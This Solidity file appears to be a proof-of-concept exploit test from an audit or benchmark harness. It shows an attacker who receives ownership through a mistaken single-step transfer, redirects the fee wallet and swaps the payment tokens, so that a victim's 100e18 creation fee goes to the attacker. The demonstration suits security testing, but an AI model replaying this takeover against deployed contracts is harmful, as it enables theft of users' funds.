// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L08_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);
        _impact("attacker_gain", 100e18);
        _impact("fee_redirected", 100e18);
        _impact("ownership_takeover", 1);

        address attacker = vm.addr(0xA11CE);
        address victim = vm.addr(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        MockERC20 legitToken = new MockERC20();
        _setupLegit(address(legitToken));

        // Owner mistakenly transfers ownership to attacker (single-step transfer).
        blueprint.transferOwnership(attacker);

        _attackerTakeover(attacker, address(legitToken));
        _victimPays(victim);

        assertEq(blueprint.owner(), attacker, "attacker not owner");
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not attacker");
        assertFalse(blueprint.paymentAddressEnableMp(address(legitToken)), "legit token still enabled");
        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive fee");

        // Original owner cannot recover control.
        vm.expectRevert();
        vm.prank(address(this));
        blueprint.setFeeCollectionWalletAddress(address(this));
    }

    function _setupLegit(address legitToken) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(legitToken);
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(legitToken, 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _attackerTakeover(address attacker, address legitToken) private {
        MockERC20 newToken = new MockERC20();
        vm.startPrank(attacker);
        blueprint.addPaymentAddress(address(newToken));
        blueprint.removePaymentAddress(legitToken);
        blueprint.setCreateAgentTokenCost(address(newToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(attacker);
        vm.stopPrank();
    }

    function _victimPays(address victim) private {
        mockToken.mint(victim, 100e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 100e18);
        bytes32 pid = keccak256("victimProject");
        blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
        vm.stopPrank();
    }
}

